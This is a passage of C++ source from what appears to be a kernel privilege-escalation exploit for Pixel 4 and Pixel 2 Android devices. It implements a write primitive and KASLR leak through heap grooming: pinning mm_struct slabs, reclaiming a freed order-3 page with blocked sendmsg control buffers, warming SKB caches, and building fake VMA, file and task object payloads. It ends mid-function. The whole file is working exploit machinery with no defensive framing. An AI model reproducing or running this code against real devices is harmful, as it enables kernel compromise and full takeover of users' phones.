/*
 * Non-perf CVE-2026-43499 write primitive and KASLR leak for the 4.14 Pixel 4
 * and 4.4 Pixel 2 ABIs.
 *
 * KASLR leak (app context): a helper child process uses the PI write primitive
 * to replace its own mm->mmap with a pair of fake VMAs whose files expose
 * mm->binfmt through the /proc/self/maps device field (two 32-bit halves).
 * The helper never exits (its mmap is intentionally corrupted); the parent
 * derives image_base from the leaked binfmt pointer, then installs the fake
 * fops channel from its own intact address space.
 */

#include "route/select_stack_write.h"

#include "common.h"
#include "kernelsnitch/kernelsnitch.h"
#include "race/threads.hpp"
#include "route/sigreturn/sigreturn_state.h"
#include "session/exploit_session.hpp"
#include "session/runtime_config.h"
#include "support/native_resource.hpp"

#include <sys/select.h>
#include <sys/socket.h>
#include <sys/timerfd.h>
#include <sys/wait.h>

#include <dirent.h>
#include <signal.h>
#include <sys/resource.h>
#include <sys/mman.h>
#include <pthread.h>

#include <algorithm>
#include <array>
#include <cerrno>
#include <cstring>
#include <memory>
#include <vector>

using namespace lsprivilege;

namespace {
    using namespace lsprivilege::kernel;

    constexpr size_t kOrder3Size = ORDER3_SIZE;

    const kernel::TargetAbiGeometry &current_abi() {
        const profile::kernel_offsets *values =
                session::g_exploit_session.profile.values();
        return profile::profile_is_linux_4_4(values) ? kernel::PIXEL2_ABI
                                                     : kernel::PIXEL4_ABI;
    }

    /* Per-target payload layouts.  Pixel 4 still uses the SKB-fragment
     * layout (offsets above its 0xe80 head delta).  Pixel 2 captures the
     * payload in a single 4 KiB anonymous user page, so every fake object
     * must live below offset 0x1000. */
    struct PayloadLayout final {
        size_t lock;
        size_t w0;
        size_t fake_task;
        size_t fops;
        size_t vma1;
        size_t vma2;
        size_t file1;
        size_t file2;
        size_t inode1;
        size_t inode2;
        size_t mount;
        size_t dentry1;
        size_t dentry2;
        size_t root_dentry;
        size_t static_name;
        size_t pair_base;
        size_t pair_count;
    };
    constexpr PayloadLayout kPixel4Payload{
            0x1350, 0x2220, 0x3200, 0x1000,
            0x2300, 0x23c0, 0x2480, 0x2580, 0x2680, 0x2700,
            0x2800, 0x2900, 0x2a00, 0x2b00, 0x2c00, 0x4000, 48};
    constexpr PayloadLayout kPixel2Payload{
            0x0010, 0x0050, 0x0110, 0x0990,
            0x0a00, 0x0ab0, 0x0b60, 0x0ba0, 0x0be0, 0x0c30,
            0x0c80, 0x0d70, 0x0de0, 0x0e50, 0x0ec0, 0x0010, 1};
    constexpr size_t kPixel2CtlBytes = 16385;
    constexpr size_t kPixel2CtlCmsgLen = 16376;
    static_assert(kPixel2Payload.static_name + 2 <= 0x1000,
                  "pixel2 payload must fit in one 4 KiB page");
    static_assert(kPixel2Payload.pair_base +
                          (kPixel2Payload.pair_count - 1) * 0x100 + 0x90 <= 0x1000,
                  "pixel2 fake waiter payload must fit in one page");
    static_assert(kPixel4Payload.pair_base +
                          (kPixel4Payload.pair_count - 1) * 0x100 + 0x90 <= 0x8e80,
                  "pixel4 fake waiter payload must fit in one order-3 frag");
    constexpr size_t kPixel2PredrainMaxBytes = 1792ULL << 20;
    constexpr size_t kPixel2PredrainMinBytes = 128ULL << 20;
    constexpr size_t kPixel2PredrainReserveBytes = 48ULL << 20;
    constexpr size_t kPixel2KASLRPostBytes = 128ULL << 20;
    constexpr size_t kPixel2PostCaptureBytes = 256ULL << 20;

    /* Pixel 4 SKB-fragment reclaim constants. */
    constexpr size_t kSpraySlabs = 16;
    constexpr size_t kReclaimPrefillMsgsTarget = 2048;
    constexpr size_t kReclaimMsgsTarget = 256;
    constexpr size_t kReclaimSocketPairs = 32;
    constexpr size_t kPairStride = 0x100;

    constexpr uint64_t kMapMagic1 = 0x1111222233334444ULL;
    constexpr uint64_t kMapMagic2 = 0x5555666677778888ULL;

    enum class PageMode { Normal, Leak };

    struct HeapState final {
        std::vector<pid_t> prepare_children;
        std::vector<int32_t> prepare_memfds;
        std::vector<pid_t> spray_children;
        std::vector<int32_t> spray_memfds;
        std::vector<pid_t> pre_children;
        std::vector<int32_t> pre_memfds;
        std::vector<pid_t> post_children;
        std::vector<int32_t> post_memfds;
        int32_t leak_memfd = -1;
        pid_t leak_child_pid = -1;
        int32_t leak_exit_fd = -1;
        int32_t reclaim_fd[2] = {-1, -1};
        std::vector<int32_t> pool_fds;
        std::vector<int32_t> reclaim_senders;
        uintptr_t page_base = 0;
        uintptr_t payload_base = 0;
        uintptr_t fake_lock = 0;
        uintptr_t fake_w0 = 0;
        uintptr_t fake_task = 0;
        uintptr_t fake_fops = 0;
        uintptr_t mm_addr = 0;
        uintptr_t fake_inode = 0;
        uintptr_t fake_vma = 0;
        uintptr_t pair_base = 0;
        int32_t next_pair = 0;
        void *capture_map = nullptr;
        size_t capture_map_len = 0;
        bool active = false;
    };

    HeapState g_heap;
    uintptr_t g_leak_owner_mm = 0;
    int32_t g_leak_start_read = -1;
    int32_t g_leak_start_write = -1;
    int32_t g_leak_gate_read = -1;
    int32_t g_leak_gate_write = -1;
    lsprivilege::kernelsnitch::kernelsnitch_shared_state *g_ks_for_child = nullptr;

    void install_exit_thread_handler();
    void terminate_extra_threads();
    void stop_ping_hold_workers();

    struct CtlPageSender final {
        volatile uint32_t go = 0;
        volatile uint32_t ready = 0;
        volatile uint32_t entered = 0;
        volatile uint32_t done = 0;
        const unsigned char *buf = nullptr;
        size_t len = 0;
        int32_t send_fd = -1;
        int32_t recv_fd = -1;
        pthread_t thread{};
        bool started = false;
        long ret = 0;
        int32_t err = 0;
    };

    constexpr size_t kCtlCaptureSenders = 32;
    CtlPageSender g_ctl_senders[kCtlCaptureSenders];
    size_t g_ctl_sender_count = 0;

    void *ctl_page_sender_thread(void *arg) {
        auto *s = static_cast<CtlPageSender *>(arg);
        __atomic_store_n(&s->ready, 1, __ATOMIC_RELEASE);
        while (__atomic_load_n(&s->go, __ATOMIC_ACQUIRE) == 0) {
            support::futex_op(reinterpret_cast<uint32_t *>(
                                      const_cast<uint32_t *>(&s->go)),
                              FUTEX_WAIT, 0, nullptr, nullptr, 0);
        }
        __atomic_store_n(&s->entered, 1, __ATOMIC_RELEASE);
        unsigned char byte = 0x5a;
        struct iovec iov {};
        iov.iov_base = &byte;
        iov.iov_len = 1;
        struct msghdr msg {};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;
        msg.msg_control = const_cast<unsigned char *>(s->buf);
        msg.msg_controllen = s->len;
        errno = 0;
        const long ret = sendmsg(s->send_fd, &msg, 0);
        const int32_t err = errno;
        s->ret = ret;
        s->err = err;
        __atomic_store_n(&s->done, 1, __ATOMIC_RELEASE);
        return nullptr;
    }

    /* Arm blocked AF_UNIX sendmsg threads whose 16385-byte control buffers
     * will be allocated by sock_kmalloc(GFP_KERNEL) only after the target slab
     * is released.  Each allocation consumes one order-3 page from the head of
     * the Unmovable free list; several senders cover the target when it was
     * freed to the tail behind a few existing blocks. */
    bool arm_ctl_page_sender(const unsigned char *buf, size_t len) {
        if (g_ctl_sender_count != 0) return false;
        for (size_t idx = 0; idx < kCtlCaptureSenders; idx++) {
            CtlPageSender &s = g_ctl_senders[idx];
            int32_t sv[2] = {-1, -1};
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) break;
            const int32_t small_sndbuf = 8192;
            (void) setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF,
                              &small_sndbuf, sizeof(small_sndbuf));
            const int32_t fl = fcntl(sv[0], F_GETFL, 0);
            if (fl >= 0) (void) fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
            const unsigned char byte = 0x41;
            for (int32_t i = 0; i < 65536; i++) {
                const ssize_t n = send(sv[0], &byte, 1, 0);
                if (n == 1) continue;
                if (n < 0 && errno == EINTR) continue;
                break;
            }
            if (fl >= 0) (void) fcntl(sv[0], F_SETFL, fl & ~O_NONBLOCK);
            s.go = 0;
            s.ready = 0;
            s.entered = 0;
            s.done = 0;
            s.ret = 0;
            s.err = 0;
            s.buf = buf;
            s.len = len;
            s.send_fd = sv[0];
            s.recv_fd = sv[1];
            if (pthread_create(&s.thread, nullptr,
                               ctl_page_sender_thread, &s) != 0) {
                close(sv[0]);
                close(sv[1]);
                s.send_fd = -1;
                s.recv_fd = -1;
                break;
            }
            s.started = true;
            g_ctl_sender_count++;
            for (int32_t i = 0; i < 100000; i++) {
                if (__atomic_load_n(&s.ready, __ATOMIC_ACQUIRE)) break;
#if defined(__aarch64__)
                __asm__ volatile("yield" ::: "memory");
#endif
            }
        }
        return g_ctl_sender_count > 0;
    }

    void stop_ctl_page_sender() {
        for (size_t idx = 0; idx < kCtlCaptureSenders; idx++) {
            CtlPageSender &s = g_ctl_senders[idx];
            if (!s.started) {
                if (s.send_fd >= 0) close(s.send_fd);
                if (s.recv_fd >= 0) close(s.recv_fd);
                s.send_fd = -1;
                s.recv_fd = -1;
                continue;
            }
            if (__atomic_load_n(&s.go, __ATOMIC_ACQUIRE) == 0) {
                __atomic_store_n(&s.go, 1, __ATOMIC_RELEASE);
                (void) support::futex_op(
                        reinterpret_cast<uint32_t *>(
                                const_cast<uint32_t *>(&s.go)),
                        FUTEX_WAKE, 1, nullptr, nullptr, 0);
            }
            unsigned char drain[4096];
            for (int32_t round = 0;
                 round < 200 &&
                 !__atomic_load_n(&s.done, __ATOMIC_ACQUIRE);
                 round++) {
                while (s.recv_fd >= 0 &&
                       recv(s.recv_fd, drain, sizeof(drain),
                            MSG_DONTWAIT) > 0) {
                }
                if (__atomic_load_n(&s.done, __ATOMIC_ACQUIRE)) break;
                usleep(1000);
            }
            if (!__atomic_load_n(&s.done, __ATOMIC_ACQUIRE) &&
                s.recv_fd >= 0) {
                close(s.recv_fd);
                s.recv_fd = -1;
                for (int32_t round = 0;
                     round < 100 &&
                     !__atomic_load_n(&s.done, __ATOMIC_ACQUIRE);
                     round++) {
                    usleep(1000);
                }
            }
            (void) pthread_join(s.thread, nullptr);
            if (s.send_fd >= 0) close(s.send_fd);
            if (s.recv_fd >= 0) close(s.recv_fd);
            s.send_fd = -1;
            s.recv_fd = -1;
            s.buf = nullptr;
            s.len = 0;
            s.started = false;
        }
        g_ctl_sender_count = 0;
    }

    bool release_ctl_page_sender() {
        if (g_ctl_sender_count == 0) return false;
        bool any_blocked = false;
        for (size_t idx = 0; idx < g_ctl_sender_count; idx++) {
            CtlPageSender &s = g_ctl_senders[idx];
            __atomic_store_n(&s.go, 1, __ATOMIC_RELEASE);
            (void) support::futex_op(
                    reinterpret_cast<uint32_t *>(
                            const_cast<uint32_t *>(&s.go)),
                    FUTEX_WAKE, 1, nullptr, nullptr, 0);
            for (int32_t i = 0; i < 100000; i++) {
                if (__atomic_load_n(&s.entered, __ATOMIC_ACQUIRE)) break;
#if defined(__aarch64__)
                __asm__ volatile("yield" ::: "memory");
#endif
            }
            /* Let the sender enter ___sys_sendmsg and allocate its control
             * buffer before waking the next one. */
            for (int32_t i = 0; i < 20; i++) {
                if (__atomic_load_n(&s.done, __ATOMIC_ACQUIRE)) break;
                usleep(100);
            }
            if (__atomic_load_n(&s.done, __ATOMIC_ACQUIRE)) {
                pr_warning("[select-spray] ctl sender %zu returned ret=%ld errno=%d\n",
                           idx, s.ret, s.err);
            } else {
                any_blocked = true;
            }
        }
        usleep(2000);
        return any_blocked;
    }

    struct PendingSelect final {
        uintptr_t target = 0;
        uintptr_t value = 0;
        uintptr_t fake_lock = 0;
        uintptr_t fake_w0 = 0;
        uintptr_t fake_task = 0;
    };
    PendingSelect g_pending;


    struct LeakIpc final {
        int32_t ok = 0;
        uintptr_t image_base = 0;
        uintptr_t mm_hint = 0;
    };

    inline void put64(unsigned char *p, size_t off, uint64_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    inline void put32(unsigned char *p, size_t off, uint32_t value) {
        memcpy(p + off, &value, sizeof(value));
    }

    int32_t main_cpu() {
        return config::runtime_config_snapshot().main_cpu;
    }

    int32_t consumer_cpu() {
        return config::runtime_config_snapshot().consumer_cpu;
    }

    pid_t clone_worker_child() {
        /* Share the parent's files/fs tables: these placeholders never open or
         * close descriptors, and avoiding dup_fd() keeps each clone fast and
         * non-sleeping while the target mm_struct slab is being filled. */
        const pid_t child = static_cast<pid_t>(
            SYSCHK(syscall(SYS_clone, SIGCHLD | CLONE_FILES | CLONE_FS,
                           nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            SYSCHK(prctl(PR_SET_PDEATHSIG, SIGKILL));
            if (getppid() == 1) _exit(0);
            /* Exit on any CPU so a batch of pinned mm objects can be reaped
             * in parallel without ever blocking the parent on CPU4. */
            cpu_set_t all;
            CPU_ZERO(&all);
            const long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
            for (long c = 0; c < ncpu && c < CPU_SETSIZE; c++) CPU_SET(static_cast<int>(c), &all);
            (void) sched_setaffinity(0, sizeof(all), &all);
            for (;;) pause();
        }
        return child;
    }

    pid_t clone_leak_child() {
        const pid_t child = static_cast<pid_t>(
            SYSCHK(syscall(SYS_clone, SIGCHLD, nullptr, nullptr, nullptr, 0)));
        if (child == 0) {
            if (g_leak_start_write >= 0) close(g_leak_start_write);
            if (g_leak_gate_write >= 0) close(g_leak_gate_write);
            if (g_leak_start_read >= 0) {
                char c = 0;
                while (read(g_leak_start_read, &c, 1) < 0 && errno == EINTR) {
                }
                close(g_leak_start_read);
            }
            if (g_ks_for_child) {
                /* Unblock SIGUSR2 before collision discovery spawns its
                 * detached pthreads so they inherit the signal mask needed by
                 * terminate_extra_threads(). */
                install_exit_thread_handler();
                lsprivilege::kernelsnitch::context_find_collisions(g_ks_for_child);
                /* Collision discovery leaves ~1024 detached pthreads asleep on
                 * futexes.  Kill and join them here so the child's mm_users
                 * drops to zero on this CPU when it exits; otherwise siblings
                 * linger and the pinned mm_struct is freed asynchronously on a
                 * different CPU, so the target slab is not discarded on the
                 * drained CPU and the order-3 reclaim misses it. */
                terminate_extra_threads();
                __atomic_store_n(&g_ks_for_child->child_ready, 1,
                                 __ATOMIC_RELEASE);
            }
            if (g_leak_gate_read >= 0) {
                char c = 0;
                while (read(g_leak_gate_read, &c, 1) < 0 && errno == EINTR) {
                }
                close(g_leak_gate_read);
            }
            _exit(0);
        }
        return child;
    }

    int32_t open_proc_mem(pid_t child) {
        char path[64];
        snprintf(path, sizeof(path), "/proc/%d/mem", child);
        return static_cast<int32_t>(SYSCHK(open(path, O_RDONLY | O_CLOEXEC)));
    }

    void kill_and_reap(pid_t child) {
        if (child <= 0) return;
        if (kill(child, SIGKILL) != 0 && errno != ESRCH) {
            return;
        }
        for (;;) {
            const pid_t w = waitpid(child, nullptr, 0);
            if (w >= 0) return;
            if (errno != EINTR) return;
        }
    }

    /* Wait for a SIGKILLed child to become a zombie without reaping it.
     * Keeping the task_struct/sighand/signal objects alive pins their
     * order-3 slab pages, including any page that shares the target slab's
     * order-3 buddy, until the reclaim burst has captured the target page. */
    void wait_for_zombie_noreap(pid_t child) {
        if (child <= 0) return;
        for (;;) {
            siginfo_t info{};
            if (waitid(P_PID, static_cast<id_t>(child), &info,
                       WEXITED | WNOWAIT) == 0) {
                return;
            }
            if (errno != EINTR) {
                pr_warning("[select-spray] waitid zombie pid=%d errno=%d\n",
                           child, errno);
                return;
            }
        }
    }

    /* Spin until a SIGKILLed child is a zombie, without reaping it, so the
     * parent keeps the main CPU and cannot let a background mm_struct
     * allocation into the active slab during a batched Pixel 4 burst. */
    void wait_for_zombie_noreap_spin(pid_t child) {
        if (child <= 0) return;
        for (;;) {
            siginfo_t info{};
            const int32_t r = waitid(P_PID, static_cast<id_t>(child), &info,
                                     WEXITED | WNOWAIT | WNOHANG);
            if (r == 0 && info.si_pid == static_cast<id_t>(child)) return;
            if (r < 0 && errno != EINTR) return;
#if defined(__aarch64__)
            __asm__ volatile("yield" ::: "memory");
#endif
        }
    }

    /* Reap without sleeping on the main CPU.  The exiting children are
     * unpinned and finish __mmput on other CPUs in parallel; busy polling
     * keeps CPU4 free of background mm_struct allocations that would otherwise
     * land in the target slab while it is being filled. */
    void kill_and_reap_spin(pid_t child) {
        if (child <= 0) return;
        (void) kill(child, SIGKILL);
        for (;;) {
            const pid_t w = waitpid(child, nullptr, WNOHANG);
            if (w == child) return;
            if (w < 0 && errno != EINTR) return;
#if defined(__aarch64__)
            __asm__ volatile("yield" ::: "memory");
#endif
        }
    }

    /* Android's phantom-process killer allows only 32 unmanaged child
     * processes per app and can even kill Termux's sshd.  Keep at most eight
     * children alive at once: clone a batch, pin every mm_struct with
     * /proc/<pid>/mem (the memfd holds mm_count), then reap the batch. */
    void allocate_pinned_memfds(size_t count, std::vector<int32_t> &fds,
                                const char *label) {
        fds.assign(count, -1);
        constexpr size_t kBatch = 8;
        constexpr size_t kProgressEvery = 128;
        pr_info("[select-spray] pinning %s mm objects 0/%zu\n", label, count);
        size_t done = 0;
        while (done < count) {
            const size_t n = std::min(kBatch, count - done);
            pid_t pids[kBatch]{};
            int32_t opened[kBatch]{};
            for (size_t i = 0; i < n; i++) {
                pids[i] = clone_worker_child();
                opened[i] = open_proc_mem(pids[i]);
            }
            for (size_t i = 0; i < n; i++) {
                kill_and_reap_spin(pids[i]);
                fds[done + i] = opened[i];
            }
            done += n;
            if ((done % kProgressEvery) == 0 || done == count) {
                pr_info("[select-spray] %s pinned %zu/%zu\n",
                        label, done, count);
            }
        }
    }

    void close_memfds(std::vector<int32_t> &fds) {
        for (int32_t &fd : fds) {
            if (fd >= 0) {
                close(fd);
                fd = -1;
            }
        }
    }

    void reap_children(std::vector<pid_t> &pids) {
        for (pid_t &pid : pids) {
            if (pid > 0) {
                kill_and_reap(pid);
                pid = 0;
            }
        }
    }

    void cleanup_heap_state(bool close_page) {
        stop_ctl_page_sender();
        stop_ping_hold_workers();
        if (g_heap.capture_map) {
            munmap(g_heap.capture_map, g_heap.capture_map_len);
            g_heap.capture_map = nullptr;
            g_heap.capture_map_len = 0;
        }
        if (g_heap.leak_exit_fd >= 0) {
            const char c = 1;
            (void) write(g_heap.leak_exit_fd, &c, 1);
            close(g_heap.leak_exit_fd);
            g_heap.leak_exit_fd = -1;
        }
        if (g_heap.leak_child_pid > 0) {
            kill_and_reap(g_heap.leak_child_pid);
            g_heap.leak_child_pid = -1;
        }
        close_memfds(g_heap.prepare_memfds);
        close_memfds(g_heap.spray_memfds);
        close_memfds(g_heap.pre_memfds);
        close_memfds(g_heap.post_memfds);
        if (g_heap.leak_memfd >= 0) {
            errno = 0;
            int cr = close(g_heap.leak_memfd);
            pr_info("[select-spray] close leak_memfd ret=%d errno=%d\n", cr, errno);
            g_heap.leak_memfd = -1;
        }
        reap_children(g_heap.prepare_children);
        reap_children(g_heap.spray_children);
        reap_children(g_heap.pre_children);
        reap_children(g_heap.post_children);
        std::vector<pid_t>().swap(g_heap.prepare_children);
        std::vector<int32_t>().swap(g_heap.prepare_memfds);
        std::vector<pid_t>().swap(g_heap.spray_children);
        std::vector<int32_t>().swap(g_heap.spray_memfds);
        std::vector<pid_t>().swap(g_heap.pre_children);
        std::vector<int32_t>().swap(g_heap.pre_memfds);
        std::vector<pid_t>().swap(g_heap.post_children);
        std::vector<int32_t>().swap(g_heap.post_memfds);
        for (int32_t fd : g_heap.pool_fds) {
            if (fd >= 0) close(fd);
        }
        g_heap.pool_fds.clear();
        g_heap.reclaim_senders.clear();
        if (close_page) {
            for (int32_t i = 0; i < 2; i++) {
                if (g_heap.reclaim_fd[i] >= 0) {
                    close(g_heap.reclaim_fd[i]);
                    g_heap.reclaim_fd[i] = -1;
                }
            }
            g_heap.active = false;
            g_heap.page_base = 0;
        }
    }

    int32_t make_pool_socketpair() {
        int32_t sv[2] = {-1, -1};
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return -1;
        int32_t sndbuf = 4 << 20;
        (void) setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        for (int32_t i = 0; i < 2; i++) {
            const int32_t fl = fcntl(sv[i], F_GETFL, 0);
            if (fl >= 0) (void) fcntl(sv[i], F_SETFL, fl | O_NONBLOCK);
            g_heap.pool_fds.push_back(sv[i]);
        }
        return sv[0];
    }

    /* Pre-allocate partially-free kmalloc-4k slabs and keep half of their SKB
     * head objects pinned.  Each reclaim send needs one 4K linear head;
     * without this warm-up that cache could allocate fresh order-3 slabs from
     * the buddy allocator during the reclaim burst and steal the target page. */
    size_t warm_skb_header_caches(unsigned char *scratch) {
        auto warm_group = [&](size_t bytes, size_t rounds, size_t per_socket) -> size_t {
            std::array<int32_t, 8> senders{};
            std::array<int32_t, 8> receivers{};
            std::array<bool, 8> active{};
            active.fill(true);
            for (size_t i = 0; i < senders.size(); i++) {
                int32_t sv[2] = {-1, -1};
                if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return 0;
                int32_t sndbuf = 4 << 20;
                (void) setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
                for (int32_t j = 0; j < 2; j++) {
                    const int32_t fl = fcntl(sv[j], F_GETFL, 0);
                    if (fl >= 0) (void) fcntl(sv[j], F_SETFL, fl | O_NONBLOCK);
                    g_heap.pool_fds.push_back(sv[j]);
                }
                senders[i] = sv[0];
                receivers[i] = sv[1];
            }
            struct iovec iov {.iov_base = scratch, .iov_len = bytes};
            struct msghdr msg {};
            msg.msg_iov = &iov;
            msg.msg_iovlen = 1;
            for (size_t r = 0; r < rounds; r++) {
                bool any = false;
                /* Fill with the kept (not drained) peers first.  This pins even
                 * a pre-existing partially-filled slab: its first new objects
                 * come from receivers 4..7 and survive the drain below. */
                for (size_t n = 0; n < senders.size(); n++) {
                    const size_t i = (n + senders.size() / 2) % senders.size();
                    if (!active[i]) continue;
                    for (size_t k = 0; k < per_socket; k++) {
                        const ssize_t sent = sendmsg(senders[i], &msg, MSG_DONTWAIT);
                        if (sent <= 0) {
                            active[i] = false;
                            break;
                        }
                        any = true;
                    }
                }
                if (!any) break;
            }
            /* Drain the first four peers: their head objects are released,
             * while the other four sockets keep every slab partially pinned. */
            unsigned char drain[4096];
            size_t drained_bytes = 0;
            for (size_t i = 0; i < receivers.size() / 2; i++) {
                for (;;) {
                    const ssize_t n = recv(receivers[i], drain, sizeof(drain), MSG_DONTWAIT);
                    if (n <= 0) break;
                    drained_bytes += static_cast<size_t>(n);
                }
            }
            return bytes ? drained_bytes / bytes : 0;
        };
        /* 4K SKB linear heads: one object per socket per round keeps each
         * 8-object slab pinned by half the peers.  Run this AFTER the prefill
         * burst while leak_memfd still pins the target slab: freeing the target
         * page and then allocating a fresh kmalloc-4k slab for the first
         * post-free message's linear head would let that slab allocation steal
         * the target page before the frag allocation.  Four drained receivers
         * leave 1600 free head objects, far more than the 256 post-free
         * messages (the remaining active receivers keep every slab pinned). */
        return warm_group(3712, 400, 1);
    }

    /* Pre-created user threads switch every allowed CPU out of any borrowed
     * lazy active_mm while the target slab is pinned, dropping mm_count. */
    constexpr size_t kPingHoldMax = CPU_SETSIZE;
    struct PingHoldWorker final {
        volatile uint32_t go = 0;
        volatile uint32_t release = 0;
        volatile uint32_t primed = 0;
        volatile uint32_t ran = 0;
        pthread_t thread{};
        int32_t cpu = -1;
        bool started = false;
    };
    PingHoldWorker *g_ping_hold = nullptr;
    std::vector<PingHoldWorker *> g_ping_hold_groups;

    void *ping_hold_thread(void *arg) {
        auto *w = static_cast<PingHoldWorker *>(arg);
        cpu_set_t set;
        CPU_ZERO(&set);
        CPU_SET(static_cast<size_t>(w->cpu), &set);
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            pr_warning("[select-spray] ping hold affinity cpu=%d errno=%d\n",
                       w->cpu, errno);
        }
        for (int32_t i = 0; i < 100000 && sched_getcpu() != w->cpu; i++) {
            sched_yield();
        }
        __atomic_store_n(&w->primed, 1, __ATOMIC_RELEASE);
        while (__atomic_load_n(&w->go, __ATOMIC_ACQUIRE) == 0) {
            (void) support::futex_op(const_cast<uint32_t *>(&w->go),
                                     FUTEX_WAIT_PRIVATE, 0, nullptr, nullptr, 0);
        }
        __atomic_store_n(&w->ran, 1, __ATOMIC_RELEASE);
        while (__atomic_load_n(&w->release, __ATOMIC_ACQUIRE) == 0) {
            (void) support::futex_op(const_cast<uint32_t *>(&w->release),
                                     FUTEX_WAIT_PRIVATE, 0, nullptr, nullptr, 0);
        }
        return nullptr;
    }

    void start_ping_hold_workers() {
        auto *group = new PingHoldWorker[kPingHoldMax];
        g_ping_hold = group;
        g_ping_hold_groups.push_back(group);
        cpu_set_t allowed;
        CPU_ZERO(&allowed);
        if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0) {
            CPU_ZERO(&allowed);
            const long n = sysconf(_SC_NPROCESSORS_ONLN);
            for (long c = 0; c < n && c < CPU_SETSIZE; c++) {
                CPU_SET(static_cast<size_t>(c), &allowed);
            }
        }
        for (size_t cpu = 0; cpu < kPingHoldMax; cpu++) {
            if (!CPU_ISSET(cpu, &allowed)) continue;
            PingHoldWorker &w = group[cpu];
            w.cpu = static_cast<int32_t>(cpu);
            if (pthread_create(&w.thread, nullptr, ping_hold_thread, &w) != 0) {
                continue;
            }
            w.started = true;
        }
        for (size_t cpu = 0; cpu < kPingHoldMax; cpu++) {
            PingHoldWorker &w = group[cpu];
            if (!w.started) continue;
            for (int32_t i = 0; i < 10000 &&
                 __atomic_load_n(&w.primed, __ATOMIC_ACQUIRE) == 0; i++) {
                sched_yield();
                usleep(100);
            }
        }
    }

    void trigger_ping_hold_workers() {
        if (!g_ping_hold) return;
        for (size_t cpu = 0; cpu < kPingHoldMax; cpu++) {
            PingHoldWorker &w = g_ping_hold[cpu];
            if (!w.started) continue;
            __atomic_store_n(&w.go, 1, __ATOMIC_RELEASE);
            (void) support::futex_op(const_cast<uint32_t *>(&w.go),
                                     FUTEX_WAKE_PRIVATE, 1, nullptr, nullptr, 0);
        }
        for (size_t cpu = 0; cpu < kPingHoldMax; cpu++) {
            PingHoldWorker &w = g_ping_hold[cpu];
            if (!w.started) continue;
            for (int32_t i = 0; i < 10000 &&
                 __atomic_load_n(&w.ran, __ATOMIC_ACQUIRE) == 0; i++) {
                sched_yield();
                usleep(100);
            }
        }
    }

    void stop_ping_hold_workers() {
        if (!g_ping_hold) return;
        for (size_t cpu = 0; cpu < kPingHoldMax; cpu++) {
            PingHoldWorker &w = g_ping_hold[cpu];
            if (!w.started) continue;
            __atomic_store_n(&w.release, 1, __ATOMIC_RELEASE);
            (void) support::futex_op(const_cast<uint32_t *>(&w.release),
                                     FUTEX_WAKE_PRIVATE, 1, nullptr, nullptr, 0);
        }
        for (size_t cpu = 0; cpu < kPingHoldMax; cpu++) {
            PingHoldWorker &w = g_ping_hold[cpu];
            if (!w.started) continue;
            (void) pthread_detach(w.thread);
        }
        g_ping_hold = nullptr;
    }

    /* Populate the Normal zone with freshly coalesced high-order blocks
     * immediately before the burst so the target SLUB page is allocated from
     * Normal, matching the GFP_KERNEL control-buffer allocation zone. */
    bool seed_normal_high_order_pages() {
        constexpr size_t kSeedBytes = 32ULL << 20;
        void *p = mmap(nullptr, kSeedBytes, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED) {
            pr_warning("[select-spray] seed mmap failed errno=%d\n", errno);
            return false;
        }
        auto *bytes = static_cast<volatile unsigned char *>(p);
        for (size_t off = 0; off < kSeedBytes; off += 4096) {
            bytes[off] = 1;
        }
        (void) munmap(p, kSeedBytes);
        return true;
    }

    /* Drain the Normal zone's MIGRATE_MOVABLE orders 0..2 with anonymous
     * pages while the target slab is still pinned, so the next MOVABLE page
     * fault after the target order-3 slab is freed splits that exact block. */
    size_t read_memfree_bytes() {
        std::FILE *f = std::fopen("/proc/meminfo", "r");
        if (!f) return 0;
        char line[128];
        size_t bytes = 0;
        while (std::fgets(line, sizeof(line), f)) {
            unsigned long kb = 0;
            if (std::sscanf(line, "MemFree: %lu kB", &kb) == 1) {
                bytes = static_cast<size_t>(kb) * 1024ULL;
                break;
            }
        }
        std::fclose(f);
        return bytes;
    }

    /* Drain order-0..2 Movable pages until MemFree is near the reserve (or
     * the minimum drain is reached), while the target slab is still pinned.
     * This makes the post-free fault loop fall through to the order-3 free
     * lists even after a previous run has left most of memory free. */
    void *predrain_movable_pages() {
        void *p = mmap(nullptr, kPixel2PredrainMaxBytes, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED) {
            pr_warning("[select-spray] predrain mmap failed errno=%d\n", errno);
            return nullptr;
        }
        auto *b = static_cast<volatile unsigned char *>(p);
        size_t allocated = 0;
        for (size_t off = 0; off < kPixel2PredrainMaxBytes; off += 4096) {
            b[off] = 1;
            allocated += 4096;
            if ((off & ((4ULL << 20) - 1)) == 0 &&
                allocated >= kPixel2PredrainMinBytes) {
                const size_t free_bytes = read_memfree_bytes();
                if (free_bytes != 0 &&
                    free_bytes <= kPixel2PredrainReserveBytes) {
                    allocated = off + 4096;
                    break;
                }
            }
        }
        pr_info("[select-spray] predrain allocated=%zuMB\n",
                allocated >> 20);
        return p;
    }
    bool prepare_capture_pages(size_t bytes) {
        if (g_heap.capture_map) return g_heap.capture_map_len >= bytes;
        void *p = mmap(nullptr, bytes,
                       PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (p == MAP_FAILED) {
            pr_warning("[select-spray] capture mmap failed errno=%d\n", errno);
            return false;
        }
        /* Pre-allocate the page-table pages for the whole capture range,
         * then drop the data pages.  Faulting payload pages after the target
         * slab is freed then allocates only Movable data pages and cannot
         * lose the target to a page-table allocation. */
        auto *base = static_cast<volatile unsigned char *>(p);
        constexpr size_t kPmd = 2ULL << 20;
